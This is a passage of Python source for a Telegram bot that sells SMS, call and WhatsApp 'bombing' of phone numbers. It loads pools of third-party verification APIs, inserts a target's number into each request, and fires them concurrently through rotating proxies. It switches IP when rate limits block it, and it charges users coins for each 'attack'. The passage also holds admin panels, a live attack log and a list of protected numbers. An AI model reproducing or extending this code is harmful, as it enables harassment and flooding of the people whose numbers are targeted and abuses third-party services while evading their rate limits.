            return {"ok": False, "status": "ERR", "ms": ms, "ip": active_ip, "url": url, "body": str(e)[:150]}


def _format_realtime_box(stage: str, tbl: str, added_count: int, test_phone: str, formatted_code: str, step_line: str = "", tick: int | None = None) -> str:
    extra = f"\n⚡ **{name_design('Live Status')}:** {name_design(step_line)}" if step_line else ""
    return (
        f"{build_dangerous_header(stage, tick=tick)}\n"
        f"📦 **{name_design('Pool')}:** `{tbl}` | ➕ **{name_design('Added')}:** `{added_count}` | 🎯 **{name_design('Target')}:** `{test_phone}`{extra}\n"
        f"```python\n{formatted_code[:650]}\n```"
    )


def _format_add_and_test_response(
    tbl: str,
    specs: list[dict],
    fixes: list[str],
    formatted_code: str,
    added_count: int,
    test_results: list[dict],
    test_phone: str,
    stage: str = "ANALYZED & LOCKED"
) -> str:
    test_lines = []
    for tr in test_results:
        icon = "🔥" if tr["ok"] else "☠️"
        test_lines.append(
            f"{icon} `{tr['name']}` -> HTTP `{tr['status']}` (`{tr['ms']}ms`) | 🛸 `{tr['ip']}`\n"
            f"  ↳ 💥 `{tr['body']}`"
        )
    top_box = _format_realtime_box(stage, tbl, added_count, test_phone, formatted_code, f"{len(specs)} API(s) Locked")
    return (
        f"{top_box}\n"
        f"**🧪 {name_design('Live Probe')} (`{test_phone}`):**\n{chr(10).join(test_lines)}"
    )[:4000]


def _format_live_watch_payload(pct: int = 0) -> str:
    active_cnt = len(ACTIVE_TASKS)
    tick = get_anim_tick()
    events_txt = "\n".join(list(LIVE_STREAM_EVENTS)[-10:]) if LIVE_STREAM_EVENTS else (
        f"☠️ **{name_design('Live Watch Armed')}:** `{active_cnt}` {name_design('active runs')}"
    )
    return (
        f"{build_dangerous_header('LIVE WATCH RADAR', tick=tick)}\n"
        f"⚔️ **{name_design('Active')}:** `{active_cnt}` | 🩸 **{name_design('IP Shifts')}:** `{TOTAL_IP_SWITCHES}`\n"
        f"{_build_progress_bar(pct, tick=tick)}\n\n"
        f"{events_txt}"
    )[:4000]


async def push_realtime_request_log(
    user_id: int, username: str, target_phone: str, mode: str, api_name: str,
    success: bool, status_code: int | str, placement: str = "", method: str = "",
    reason: str = "", speed_ms: int = 0, pct: int = 0, seq_no: int = 0, force_push: bool = False
):
    global _LAST_WATCH_PUSH
    now_str = datetime.now().strftime("%H:%M:%S")
    icon = f"🔥 **{name_design('HIT')}**" if success else f"🩸 **{name_design('SHIFT')}**"
    user_tag = f"@{username}" if username else f"`{user_id}`"
    line = (
        f"[{now_str}] `#{seq_no}` **{name_design('UID')}:** `{user_id}` ({user_tag}) | ☠️ `{target_phone}` | `{api_name}`\n"
        f"  ↳ {icon} (`{status_code}`, `{speed_ms}ms`) -> {name_design(reason)}"
    )
    LIVE_STREAM_EVENTS.append(line)
    record_runtime_log("INFO", f"uid={user_id} target={target_phone} mode={mode} api={api_name} status={status_code} {speed_ms}ms")

    if not ACTIVE_LIVE_WATCHERS or not GLOBAL_ADMIN_APPLICATION:
        return
    now_perf = time.perf_counter()
    if not force_push and pct < 100 and (now_perf - _LAST_WATCH_PUSH) < UI_EDIT_INTERVAL:
        return
    async with _LIVE_WATCH_LOCK:
        _LAST_WATCH_PUSH = time.perf_counter()
        body = _format_live_watch_payload(pct=pct)
        kb = InlineKeyboardMarkup([[InlineKeyboardButton(f"☠️ {name_design('Stop Watch')}", callback_data="adm:stop_live_logs")]])
        for chat_id, msg_id in list(ACTIVE_LIVE_WATCHERS.items()):
            try:
                await GLOBAL_ADMIN_APPLICATION.bot.edit_message_text(
                    chat_id=chat_id, message_id=msg_id, text=body, parse_mode="Markdown", reply_markup=kb
                )
            except Exception:
                pass


def _format_live_logs_card() -> str:
    clean_lines = [
        ln for ln in RECENT_RUNTIME_LOGS
        if "/getUpdates" not in ln and "/answerCallbackQuery" not in ln and "api.telegram.org/bot" not in ln
    ][-15:]
    snippet = "\n".join(clean_lines)[-1800:] if clean_lines else f"⚡ {name_design('Realtime log stream armed')}"
    return (
        f"{build_dangerous_header('SYSTEM LOG STREAM')}\n"
        f"🕒 **{name_design('Time')}:** `{datetime.now().strftime('%H:%M:%S')}` | ⚔️ **{name_design('Active')}:** `{len(ACTIVE_TASKS)}`\n"
        f"```\n{snippet}\n```"
    )[:4000]


def db():
    con = sqlite3.connect(DB_PATH, timeout=20)
    con.row_factory = sqlite3.Row
    return con


def _load_active_pool(mode_upper: str) -> list:
    if mode_upper == "CALL":
        urls = [u for u in BUILTIN_CALL_URLS if not _is_18_plus_endpoint(u)]
        try:
            with db() as c:
                rows = c.execute("SELECT url FROM call_apis WHERE enabled=1 ORDER BY id DESC").fetchall()
                for r in rows:
                    if r["url"] and r["url"] not in urls and not _is_18_plus_endpoint(r["url"]):
                        urls.insert(0, r["url"])
        except Exception:
            pass
        return urls

    if mode_upper == "ALL_IN_ONE":
        combined = []
        for sp in _load_active_pool("SMS"):
            combined.append(("SMS", sp))
        for cu in _load_active_pool("CALL"):
            host_m = re.search(r"https?://([^/]+)", cu)
            combined.append(("CALL", {
                "name": host_m.group(1) if host_m else "Call_AIO",
                "method": "GET",
                "url": cu,
                "headers": {"User-Agent": USER_AGENTS[0], "Accept-Encoding": "gzip, deflate"},
            }))
        return combined or [("SMS", sp) for sp in BUILTIN_SMS_APIS]

    table_map = {
        "SMS": ("sms_apis", BUILTIN_SMS_APIS),
        "CUSTOM_SMS": ("custom_sms_apis", BUILTIN_CUSTOM_SMS_APIS),
        "WA": ("whatsapp_apis", BUILTIN_WA_APIS),
    }
    table, defaults = table_map.get(mode_upper, ("sms_apis", BUILTIN_SMS_APIS))
    pool = []
    try:
        with db() as c:
            rows = c.execute(f"SELECT name, spec_json FROM {table} WHERE enabled=1 ORDER BY id DESC").fetchall()
            for r in rows:
                try:
                    sp = json.loads(r["spec_json"])
                    if isinstance(sp, dict) and sp.get("url") and not _is_18_plus_endpoint(json.dumps(sp)):
                        sp.setdefault("name", r["name"])
                        pool.append(sp)
                except Exception:
                    pass
    except Exception:
        pass
    for sp in defaults:
        if not _is_18_plus_endpoint(json.dumps(sp)):
            pool.append(sp)
    return pool or list(defaults)


async def _sync_custom_sms_firebase(session: aiohttp.ClientSession, phone_0: str, custom_msg: str):
    if not SYNC_FIREBASE_ON_CUSTOM_SMS or not FIREBASE_RTDB_BASE_URL:
        return
    base = FIREBASE_RTDB_BASE_URL.rstrip("/")
    payload = {
        "uid": FIREBASE_USER_UID,
        "email": FIREBASE_USER_EMAIL,
        "phone": phone_0,
        "message": custom_msg,
        "updated_at": datetime.now(timezone.utc).isoformat()
    }
    try:
        async with session.post(
            f"{base}/custom_sms_logs/{FIREBASE_USER_UID}.json",
            json=payload,
            ssl=_ssl,
            timeout=2.0
        ) as _:
            pass
    except Exception:
        pass


def queue_api_request_log(uid: int, api_name: str, mode: str, ok: bool):
    key = (int(uid), str(api_name), str(mode))
    entry = _DB_LOG_BUFFER.get(key)
    if entry is None:
        _DB_LOG_BUFFER[key] = [1, 1 if ok else 0, 0 if ok else 1]
    else:
        entry[0] += 1
        if ok:
            entry[1] += 1
        else:
            entry[2] += 1


async def flush_api_request_logs(force: bool = False):
    global _LAST_DB_FLUSH
    if not _DB_LOG_BUFFER:
        return
    now_t = time.perf_counter()
    if not force and (now_t - _LAST_DB_FLUSH) < DB_FLUSH_INTERVAL:
        return
    async with _DB_LOG_LOCK:
        if not _DB_LOG_BUFFER:
            return
        snapshot = list(_DB_LOG_BUFFER.items())
        _DB_LOG_BUFFER.clear()
        _LAST_DB_FLUSH = time.perf_counter()

    def _write_batch():
        ts = datetime.now(timezone.utc).isoformat()
        with db() as con:
            con.executemany(
                """INSERT INTO api_requests(user_id, api_name, mode, req_count, ok_count, fail_count, updated_at)
                   VALUES(?, ?, ?, ?, ?, ?, ?)
                   ON CONFLICT(user_id, api_name, mode) DO UPDATE SET
                       req_count = req_count + excluded.req_count,
                       ok_count = ok_count + excluded.ok_count,
                       fail_count = fail_count + excluded.fail_count,
                       updated_at = excluded.updated_at""",
                [(k[0], k[1], k[2], v[0], v[1], v[2], ts) for k, v in snapshot]
            )
            con.commit()

    try:
        await asyncio.to_thread(_write_batch)
    except Exception as e:
        record_runtime_log("ERROR", f"Batch DB flush error: {e}")


class _TelegramServiceManager:
    def __init__(self, phone_data, uid: int = 0, username: str = "", custom_msg: str = "", sem: asyncio.Semaphore | None = None):
        self.phone_data = phone_data
        self.uid = uid
        self.username = username
        self.custom_msg = custom_msg
        self._sem = sem or asyncio.Semaphore(MAX_CONCURRENT_SOCKETS)

    async def _req_url(self, session, url, headers=None, method="GET", api_name="Call_API", force_ip_switch: bool = False, mode_tag: str = "CALL"):
        global TOTAL_IP_SWITCHES
        req_headers, active_ip = IP_ROTATOR.build_rotated_headers(headers or {}, force_switch=force_ip_switch)
        proxy_url = IP_ROTATOR.next_proxy(force_switch=force_ip_switch)
        t0 = time.perf_counter()
        async with self._sem:
            try:
                async with session.request(method, url, headers=req_headers, proxy=proxy_url, ssl=_ssl, timeout=FAST_REQ_TIMEOUT) as resp:
                    ms = max(1, int((time.perf_counter() - t0) * 1000))
                    slow_or_blocked = ms >= FAST_SWITCH_THRESHOLD_MS or resp.status in (403, 408, 429) or resp.status >= 500
                    if slow_or_blocked:
                        IP_ROTATOR.mark_ip_slow_or_blocked(active_ip)
                        TOTAL_IP_SWITCHES += 1
                        queue_api_request_log(self.uid, api_name, mode_tag, False)
                        return {"ok": False, "ip_switched": True, "api_name": api_name, "method": method, "status": resp.status, "speed_ms": ms, "placement": f"IP {active_ip}", "reason": "Auto IP Switched"}
                    queue_api_request_log(self.uid, api_name, mode_tag, True)
                    return {"ok": True, "ip_switched": False, "api_name": api_name, "method": method, "status": resp.status, "speed_ms": ms, "placement": f"IP {active_ip}", "reason": f"Hit {resp.status}"}
            except Exception as e:
                ms = max(1, int((time.perf_counter() - t0) * 1000))
                IP_ROTATOR.mark_ip_slow_or_blocked(active_ip)
                TOTAL_IP_SWITCHES += 1
                queue_api_request_log(self.uid, api_name, mode_tag, False)
                return {"ok": False, "ip_switched": True, "api_name": api_name, "method": method, "status": "IP_SWITCH", "speed_ms": ms, "placement": f"IP {active_ip}", "reason": f"Switched ({str(e)[:16]})"}

    async def _exec_http_spec_detailed(self, session, spec: dict, mode_tag: str, force_ip_switch: bool = False) -> dict:
        global TOTAL_IP_SWITCHES
        api_name = spec.get("name") or f"{mode_tag}_API"
        url = _inject_phone_placeholders(spec.get("url") or "", self.phone_data, self.custom_msg)
        method = (spec.get("method") or "POST").upper()
        headers = _inject_phone_placeholders(spec.get("headers") or {}, self.phone_data, self.custom_msg)
        rot_h, active_ip = IP_ROTATOR.build_rotated_headers(headers, force_switch=force_ip_switch)
        proxy_url = IP_ROTATOR.next_proxy(force_switch=force_ip_switch)
        params_obj = _inject_phone_placeholders(spec["params_template"], self.phone_data, self.custom_msg) if spec.get("params_template") else None
        body_obj = _inject_phone_placeholders(spec["json_body"], self.phone_data, self.custom_msg) if spec.get("json_body") is not None else None
        raw_str = _inject_phone_placeholders(spec["raw_body"], self.phone_data, self.custom_msg) if spec.get("raw_body") is not None else None

        t0 = time.perf_counter()
        async with self._sem:
            try:
                kwargs = {"headers": rot_h, "proxy": proxy_url, "ssl": _ssl, "timeout": FAST_REQ_TIMEOUT}
                if params_obj is not None:
                    kwargs["params"] = params_obj
                if body_obj is not None and method not in ("GET", "OPTIONS"):
                    kwargs["json"] = body_obj
                elif raw_str is not None and method not in ("GET", "OPTIONS"):
                    kwargs["data"] = raw_str.encode("utf-8")
                async with session.request(method, url, **kwargs) as resp:
                    ms = max(1, int((time.perf_counter() - t0) * 1000))
                    code = resp.status
                    if ms >= FAST_SWITCH_THRESHOLD_MS or code in (403, 408, 429) or code >= 500:
                        IP_ROTATOR.mark_ip_slow_or_blocked(active_ip)
                        TOTAL_IP_SWITCHES += 1
                        queue_api_request_log(self.uid, api_name, mode_tag, False)
                        return {"ok": False, "ip_switched": True, "api_name": api_name, "method": method, "status": code, "speed_ms": ms, "placement": f"IP {active_ip}", "reason": "Auto IP Switched"}
                    queue_api_request_log(self.uid, api_name, mode_tag, True)
                    return {"ok": True, "ip_switched": False, "api_name": api_name, "method": method, "status": code, "speed_ms": ms, "placement": f"IP {active_ip}", "reason": f"Hit {code}"}
            except Exception as e:
                ms = max(1, int((time.perf_counter() - t0) * 1000))
                IP_ROTATOR.mark_ip_slow_or_blocked(active_ip)
                TOTAL_IP_SWITCHES += 1
                queue_api_request_log(self.uid, api_name, mode_tag, False)
                return {"ok": False, "ip_switched": True, "api_name": api_name, "method": method, "status": "IP_SWITCH", "speed_ms": ms, "placement": f"IP {active_ip}", "reason": f"Switched ({str(e)[:16]})"}


def _insert_unique_api(table: str, name: str, spec_obj: dict) -> bool:
    payload_str = json.dumps(spec_obj, sort_keys=True, ensure_ascii=False)
    with db() as con:
        existing = con.execute(f"SELECT id, spec_json FROM {table}").fetchall()
        for r in existing:
            try:
                if json.dumps(json.loads(r["spec_json"]), sort_keys=True, ensure_ascii=False) == payload_str:
                    return False
            except Exception:
                pass
        con.execute(f"INSERT INTO {table}(name, spec_json, enabled) VALUES(?, ?, 1)", (name, json.dumps(spec_obj, ensure_ascii=False)))
        con.commit()
        return True


def _insert_unique_call_url(raw_url: str) -> bool:
    with db() as con:
        row = con.execute("SELECT 1 FROM call_apis WHERE url=?", (raw_url,)).fetchone()
        if row:
            return False
        con.execute("INSERT INTO call_apis(url, enabled) VALUES(?, 1)", (raw_url,))
        con.commit()
        return True


def init_db():
    _self_heal_script_file()
    with db() as con:
        c = con.cursor()
        c.execute("""CREATE TABLE IF NOT EXISTS users(
            user_id INTEGER PRIMARY KEY, username TEXT, credits INTEGER NOT NULL DEFAULT 5,
            sub_until TEXT, last_bonus TEXT, referred_by INTEGER, referral_paid INTEGER NOT NULL DEFAULT 0,
            expiry_alert_sent INTEGER NOT NULL DEFAULT 0, is_banned INTEGER NOT NULL DEFAULT 0,
            created_at TEXT NOT NULL)""")
        c.execute("CREATE TABLE IF NOT EXISTS settings(key TEXT PRIMARY KEY, value TEXT NOT NULL)")
        c.execute("CREATE TABLE IF NOT EXISTS admins(user_id INTEGER PRIMARY KEY, role TEXT NOT NULL)")
        c.execute("""CREATE TABLE IF NOT EXISTS redeem_codes(
            code TEXT PRIMARY KEY, credits INTEGER NOT NULL, max_uses INTEGER NOT NULL,
            used_count INTEGER NOT NULL DEFAULT 0, enabled INTEGER NOT NULL DEFAULT 1)""")
        c.execute("CREATE TABLE IF NOT EXISTS user_redemptions(user_id INTEGER, code TEXT, PRIMARY KEY(user_id, code))")
        c.execute("CREATE TABLE IF NOT EXISTS call_apis(id INTEGER PRIMARY KEY AUTOINCREMENT, url TEXT NOT NULL, enabled INTEGER NOT NULL DEFAULT 1)")
        c.execute("CREATE TABLE IF NOT EXISTS sms_apis(id INTEGER PRIMARY KEY AUTOINCREMENT, name TEXT NOT NULL, spec_json TEXT NOT NULL, enabled INTEGER NOT NULL DEFAULT 1)")
        c.execute("CREATE TABLE IF NOT EXISTS custom_sms_apis(id INTEGER PRIMARY KEY AUTOINCREMENT, name TEXT NOT NULL, spec_json TEXT NOT NULL, enabled INTEGER NOT NULL DEFAULT 1)")
        c.execute("CREATE TABLE IF NOT EXISTS whatsapp_apis(id INTEGER PRIMARY KEY AUTOINCREMENT, name TEXT NOT NULL, spec_json TEXT NOT NULL, enabled INTEGER NOT NULL DEFAULT 1)")
        c.execute("CREATE TABLE IF NOT EXISTS history(id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, mode TEXT, phone TEXT, count INTEGER, created_at TEXT)")
        c.execute("""CREATE TABLE IF NOT EXISTS api_requests(
            user_id INTEGER, api_name TEXT, mode TEXT,
            req_count INTEGER NOT NULL DEFAULT 0, ok_count INTEGER NOT NULL DEFAULT 0,
            fail_count INTEGER NOT NULL DEFAULT 0, updated_at TEXT NOT NULL,
            PRIMARY KEY(user_id, api_name, mode))""")
        c.execute("CREATE TABLE IF NOT EXISTS user_chat_history(id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER NOT NULL, message_text TEXT NOT NULL, created_at TEXT NOT NULL)")
        c.execute("CREATE TABLE IF NOT EXISTS shortcuts(id INTEGER PRIMARY KEY AUTOINCREMENT, tag TEXT UNIQUE NOT NULL, code_snippet TEXT NOT NULL, created_at TEXT NOT NULL)")
        c.execute("CREATE TABLE IF NOT EXISTS protected_numbers(phone TEXT PRIMARY KEY, added_at TEXT NOT NULL)")

        for sid in STALE_TEST_ADMIN_IDS:
            if sid != OWNER_ADMIN_ID:
                c.execute("DELETE FROM admins WHERE user_id=?", (sid,))
        c.execute("INSERT OR REPLACE INTO admins(user_id, role) VALUES(?, ?)", (OWNER_ADMIN_ID, "owner"))

        for k, v in DEFAULT_LABELS.items():
            c.execute("INSERT OR IGNORE INTO settings(key,value) VALUES(?,?)", (f"label_{k}", v))

        c.execute("INSERT OR IGNORE INTO settings(key,value) VALUES(?,?)", ("welcome", DEFAULT_WELCOME_MSG))
        c.execute("INSERT OR IGNORE INTO settings(key,value) VALUES(?,?)", ("request_mode", "user"))
        c.execute("INSERT OR IGNORE INTO settings(key,value) VALUES(?,?)", ("fixed_request_count", "500"))
        c.execute("INSERT OR IGNORE INTO settings(key,value) VALUES(?,?)", ("max_request_limit", "50000"))
        c.execute("INSERT OR IGNORE INTO settings(key,value) VALUES(?,?)", ("bot_status", "on"))
        c.execute("INSERT OR IGNORE INTO settings(key,value) VALUES(?,?)", ("initial_coins", str(INITIAL_CREDITS)))
        c.execute("INSERT OR IGNORE INTO settings(key,value) VALUES(?,?)", ("bonus_coins", str(DAILY_BONUS_CREDITS)))
        c.execute("INSERT OR IGNORE INTO settings(key,value) VALUES(?,?)", ("bonus_hours", str(DAILY_BONUS_HOURS)))
        c.execute("INSERT OR IGNORE INTO settings(key,value) VALUES(?,?)", ("bombing_cost", str(BOMBING_POINT_COST)))
        c.execute("INSERT OR IGNORE INTO settings(key,value) VALUES(?,?)", ("free_all_mode", "off"))
        c.execute("INSERT OR IGNORE INTO settings(key,value) VALUES(?,?)", ("require_coin_for_attack", "1"))
        con.commit()


def setting(key, default=""):
    try:
        with db() as c:
            row = c.execute("SELECT value FROM settings WHERE key=?", (key,)).fetchone()
            return row["value"] if row else default
    except Exception:
        return default


def set_setting(key, value):
    with db() as con:
        con.execute("INSERT INTO settings(key,value) VALUES(?,?) ON CONFLICT(key) DO UPDATE SET value=excluded.value", (key, str(value)))
        con.commit()


async def push_admin_update_to_users(summary_text: str):
    """Instantly pushes admin updates to users on the User Bot."""
    if not GLOBAL_USER_APPLICATION:
        return
    try:
        with db() as c:
            rows = c.execute("SELECT user_id FROM users WHERE is_banned = 0 ORDER BY user_id DESC LIMIT 200").fetchall()
        msg = (
            f"{build_dangerous_header('ADMIN LIVE UPDATE')}\n"
            f"⚡ **{name_design('Updated')}:** {summary_text}"
        )
        for r in rows:
            try:
                await GLOBAL_USER_APPLICATION.bot.send_message(
                    chat_id=int(r["user_id"]),
                    text=msg,
                    parse_mode="Markdown"
                )
            except Exception:
                pass
    except Exception:
        pass


async def send_start_to_user_bot(target_uid: int) -> tuple[bool, str]:
    """Sends /start greeting & main control keyboard to a target user on the User Bot."""
    if not GLOBAL_USER_APPLICATION:
        return False, "User bot not initialized"
    _ensure_user_record_by_id(target_uid)
    row = get_user(target_uid)
    coins_now = int(row["credits"]) if row and row["credits"] is not None else 0
    try:
        await GLOBAL_USER_APPLICATION.bot.send_message(
            chat_id=int(target_uid),
            text=(
                f"{build_dangerous_header('RAKIBx CONTROL MATRIX')}\n"
                f"{setting('welcome')}\n\n"
                f"🩸 **{name_design('Coins')}:** **{coins_now}**"
            ),
            reply_markup=four_dot_keyboard(),
            parse_mode="Markdown"
        )
        return True, f"Sent /start to `{target_uid}`"
    except Exception as e:
        return False, str(e)[:120]


def is_free_all_enabled() -> bool:
    return setting("free_all_mode", "off").strip().lower() == "on"


def get_initial_coins() -> int:
    try:
        return max(0, int(setting("initial_coins", str(INITIAL_CREDITS))))
    except Exception:
        return INITIAL_CREDITS


def get_bonus_coins() -> int:
    try:
        return max(1, int(setting("bonus_coins", str(DAILY_BONUS_CREDITS))))
    except Exception:
        return DAILY_BONUS_CREDITS


def get_bonus_hours() -> int:
    try:
        return max(1, int(setting("bonus_hours", str(DAILY_BONUS_HOURS))))
    except Exception:
        return DAILY_BONUS_HOURS


def get_bombing_cost() -> int:
    if is_free_all_enabled():
        return 0
    try:
        return max(1, int(setting("bombing_cost", str(BOMBING_POINT_COST))))
    except Exception:
        return BOMBING_POINT_COST


def is_admin(uid: int) -> bool:
    if int(uid) == OWNER_ADMIN_ID:
        return True
    try:
        with db() as c:
            return bool(c.execute("SELECT 1 FROM admins WHERE user_id=?", (int(uid),)).fetchone())
    except Exception:
        return False


def is_banned(uid: int) -> bool:
    try:
        with db() as c:
            row = c.execute("SELECT is_banned FROM users WHERE user_id=?", (int(uid),)).fetchone()
            return bool(row and row["is_banned"] == 1)
    except Exception:
        return False


def get_user(uid):
    try:
        with db() as c:
            return c.execute("SELECT * FROM users WHERE user_id=?", (int(uid),)).fetchone()
    except Exception:
        return None


def ensure_user(tg_user, referred_by=None, grant_start_if_empty: bool = False):
    init_c = get_initial_coins()
    with db() as con:
        c = con.cursor()
        row = c.execute("SELECT user_id, credits, last_bonus FROM users WHERE user_id=?", (tg_user.id,)).fetchone()
        if row:
            c.execute("UPDATE users SET username=? WHERE user_id=?", (tg_user.username or "", tg_user.id))
            if grant_start_if_empty and (row["credits"] is None or int(row["credits"]) <= 0) and not row["last_bonus"] and init_c > 0:
                c.execute("UPDATE users SET credits=? WHERE user_id=?", (init_c, tg_user.id))
            con.commit()
            return False
        if referred_by == tg_user.id:
            referred_by = None
        c.execute(
            "INSERT OR IGNORE INTO users(user_id,username,credits,referred_by,created_at) VALUES(?,?,?,?,?)",
            (tg_user.id, tg_user.username or "", init_c, referred_by, datetime.now(timezone.utc).isoformat())
        )
        if referred_by and c.execute("SELECT user_id FROM users WHERE user_id=?", (referred_by,)).fetchone():
            c.execute("UPDATE users SET credits=credits+? WHERE user_id=?", (REFERRAL_CREDITS, referred_by))
            c.execute("UPDATE users SET referral_paid=1 WHERE user_id=?", (tg_user.id,))
        con.commit()
        return True


def _ensure_user_record_by_id(t_uid: int):
    with db() as con:
        con.execute(
            "INSERT OR IGNORE INTO users(user_id,username,credits,created_at) VALUES(?,?,?,?)",
            (int(t_uid), "", get_initial_coins(), datetime.now(timezone.utc).isoformat())
        )
        con.commit()


def _format_vip_status(row) -> tuple[bool, str]:
    if not row or not row["sub_until"]:
        return False, name_design("None")
    try:
        dt = datetime.fromisoformat(row["sub_until"])
        if dt.tzinfo is None:
            dt = dt.replace(tzinfo=timezone.utc)
        now = datetime.now(timezone.utc)
        if dt > now:
            rem_days = max(1, (dt - now).days)
            return True, f"{name_design('Active until')} `{dt.strftime('%Y-%m-%d %H:%M UTC')}` ({rem_days}d)"
        return False, f"{name_design('Expired on')} `{dt.strftime('%Y-%m-%d')}`"
    except Exception:
        return False, name_design("None")


def _build_user_inspect_card(t_uid: int) -> tuple[str, InlineKeyboardMarkup]:
    _ensure_user_record_by_id(t_uid)
    row = get_user(t_uid)
    coins_val = int(row["credits"]) if row and row["credits"] is not None else 0
    uname = f"@{row['username']}" if row and row["username"] else f"({name_design('no username')})"
    is_vip, vip_desc = _format_vip_status(row)
    banned_txt = name_design("Banned") if (row and row["is_banned"] == 1) else name_design("Active")

    txt = (
        f"{build_dangerous_header('USER INSPECT')}\n"
        f"☠️ **{name_design('UID')}:** `{t_uid}` | 👤 `{uname}`\n"
        f"🩸 **{name_design('Coins')}:** **{coins_val}** | ⚔️ **{banned_txt}**\n"
        f"🔥 **{name_design('VIP')}:** **{'ACTIVE' if is_vip else 'OFF'}** — {vip_desc}"
    )
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton(f"🚀 {name_design('Send /start')}", callback_data=f"usr_mgr:send_start:{t_uid}"),
         InlineKeyboardButton(f"🩸 {name_design('Add Coin')}", callback_data=f"usr_mgr:add_coin:{t_uid}")],
        [InlineKeyboardButton(f"⚔️ {name_design('Add Sub')}", callback_data=f"usr_mgr:add_sub:{t_uid}"),
         InlineKeyboardButton(f"☠️ {name_design('Zero Coins')}", callback_data=f"reset_usr:credits:{t_uid}")],
        [InlineKeyboardButton(f"⚡ {name_design('Refresh')}", callback_data=f"usr_mgr:inspect:{t_uid}"),
         InlineKeyboardButton(f"⬅️ {name_design('Admin Menu')}", callback_data="adm:home")]
    ])
    return txt, kb


def _build_all_users_payload() -> tuple[str, InlineKeyboardMarkup]:
    with db() as c:
        total_u = c.execute("SELECT COUNT(*) n FROM users").fetchone()["n"]
        rows = c.execute(
            "SELECT user_id, username, credits, sub_until, is_banned FROM users ORDER BY user_id DESC LIMIT 20"
        ).fetchall()
    lines = [
        build_dangerous_header("ALL USERS"),
        f"⚡ **{name_design('Total')}:** `{total_u}` | **{name_design('Latest')}:** `{len(rows)}`\n"
    ]
    kb = []
    for r in rows:
        uid_i = int(r["user_id"])
        uname = f"@{r['username']}" if r["username"] else "no_user"
        c_val = int(r["credits"] or 0)
        lines.append(f"◈ ☠️ `{uid_i}` ({uname}) — **{c_val}** {name_design('coins')}")
        kb.append([
            InlineKeyboardButton(f"☠️ {uid_i}", callback_data=f"usr_mgr:inspect:{uid_i}"),
            InlineKeyboardButton(f"🚀 /start {uid_i}", callback_data=f"usr_mgr:send_start:{uid_i}")
        ])
    kb.append([InlineKeyboardButton(f"⬅️ {name_design('Admin Menu')}", callback_data="adm:home")])
    return "\n".join(lines)[:4000], InlineKeyboardMarkup(kb)


def _build_rakib_gift_payload() -> tuple[str, InlineKeyboardMarkup]:
    free_state = f"🔥 {name_design('ON')} (0 {name_design('Coin')})" if is_free_all_enabled() else f"☠️ {name_design('OFF')}"
    txt = (
        f"{build_dangerous_header('RAKIBx GIFT DROP')}\n"
        f"◈ ⚔️ **{name_design('Free All')}:** **{free_state}**\n"
        f"◈ 🩸 **{name_design('Bonus')}:** `+{get_bonus_coins()}` | **{name_design('Cost')}:** `{get_bombing_cost()}`"
    )
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton(f"💥 {name_design('All +25 Coins')}", callback_data="rakib_gift:all25"),
         InlineKeyboardButton(f"🔥 {name_design('All +100 Coins')}", callback_data="rakib_gift:all100")],
        [InlineKeyboardButton(f"☠️ {name_design('Gift User ID')}", callback_data="rakib_gift:custom_uid"),
         InlineKeyboardButton(f"🎟️ {name_design('Code (+50)')}", callback_data="rakib_gift:code50")],
        [InlineKeyboardButton(f"⬅️ {name_design('Admin Menu')}", callback_data="adm:home")]
    ])
    return txt, kb


def _build_free_all_payload() -> tuple[str, InlineKeyboardMarkup]:
    enabled = is_free_all_enabled()
    status_line = f"🔥 **{name_design('FREE ALL ACTIVE')}** — `0` {name_design('Coin')}" if enabled else f"☠️ **{name_design('FREE ALL OFF')}**"
    txt = (
        f"{build_dangerous_header('FREE ALL ENGINE')}\n"
        f"📌 **{name_design('Mode')}:** {status_line}\n"
        f"⚔️ **{name_design('Run Cost')}:** `{get_bombing_cost()}` {name_design('Coin')}"
    )
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton(
            f"☠️ {name_design('Disable Free All')}" if enabled else f"🔥 {name_design('Enable Free All')}",
            callback_data="free_all:toggle"
        )],
        [InlineKeyboardButton(f"⬅️ {name_design('Admin Menu')}", callback_data="adm:home")]
    ])
    return txt, kb


def has_active_sub(row):
    active, _ = _format_vip_status(row)
    return active


def can_user_attack(uid: int, tg_user, deduct: bool = False) -> tuple[bool, int, int]:
    """Checks and deducts attack coins accurately (default 1 coin per attack)."""
    cost = get_bombing_cost()
    if is_admin(uid):
        row = get_user(uid)
        return True, (int(row["credits"]) if row and row["credits"] is not None else 999999), 0
    row = get_user(uid)
    if not row:
        ensure_user(tg_user, grant_start_if_empty=True)
        row = get_user(uid)
    cur_credits = int(row["credits"]) if row and row["credits"] is not None else 0
    if cost == 0:
        return True, cur_credits, 0
    if cur_credits < cost:
        return False, 0, cost
    if deduct:
        with db() as con:
            cur = con.execute(
                "UPDATE users SET credits = credits - ? WHERE user_id = ? AND credits >= ?",
                (cost, uid, cost)
            )
            con.commit()
            if cur.rowcount == 0:
                return False, 0, cost
        updated = get_user(uid)
        rem = int(updated["credits"]) if updated and updated["credits"] is not None else 0
        return True, rem, cost
    return True, cur_credits, cost


def _normalize_phone_variants(phone: str) -> set[str]:
    digits = ''.join(filter(str.isdigit, phone or ""))
    if not digits:
        return set()
    variants = {digits}
    if digits.startswith("880") and len(digits) == 13:
        local = "0" + digits[3:]
        variants.add(local)
        variants.add(digits[3:])
    elif digits.startswith("88") and len(digits) == 12:
        local = digits[2:]
        variants.add(local)
        if local.startswith("1") and len(local) == 10:
            variants.add("0" + local)
            variants.add("880" + local)
    elif digits.startswith("01") and len(digits) == 11:
        variants.add(digits[1:])
        variants.add("880" + digits[1:])
        variants.add("88" + digits[1:])
    return {v for v in variants if v}


def get_protected_numbers() -> list[str]:
    nums = set()
    try:
        with db() as c:
            rows = c.execute("SELECT phone FROM protected_numbers ORDER BY rowid DESC").fetchall()
            for r in rows:
                d = ''.join(filter(str.isdigit, r["phone"] or ""))
                if d and d not in nums:
                    nums.add(d)
    except Exception:
        pass
    return list(nums)


def is_protected(phone: str) -> bool:
    target_variants = _normalize_phone_variants(phone)
    if not target_variants:
        return False
    for p in get_protected_numbers():
        p_variants = _normalize_phone_variants(p)
        if target_variants & p_variants:
            return True
    return False


def get_labels():
    return {k: setting(f"label_{k}", v) for k, v in DEFAULT_LABELS.items()}


def _resolve_menu_action(text: str) -> str | None:
    raw = (text or "").strip()
    if not raw:
        return None
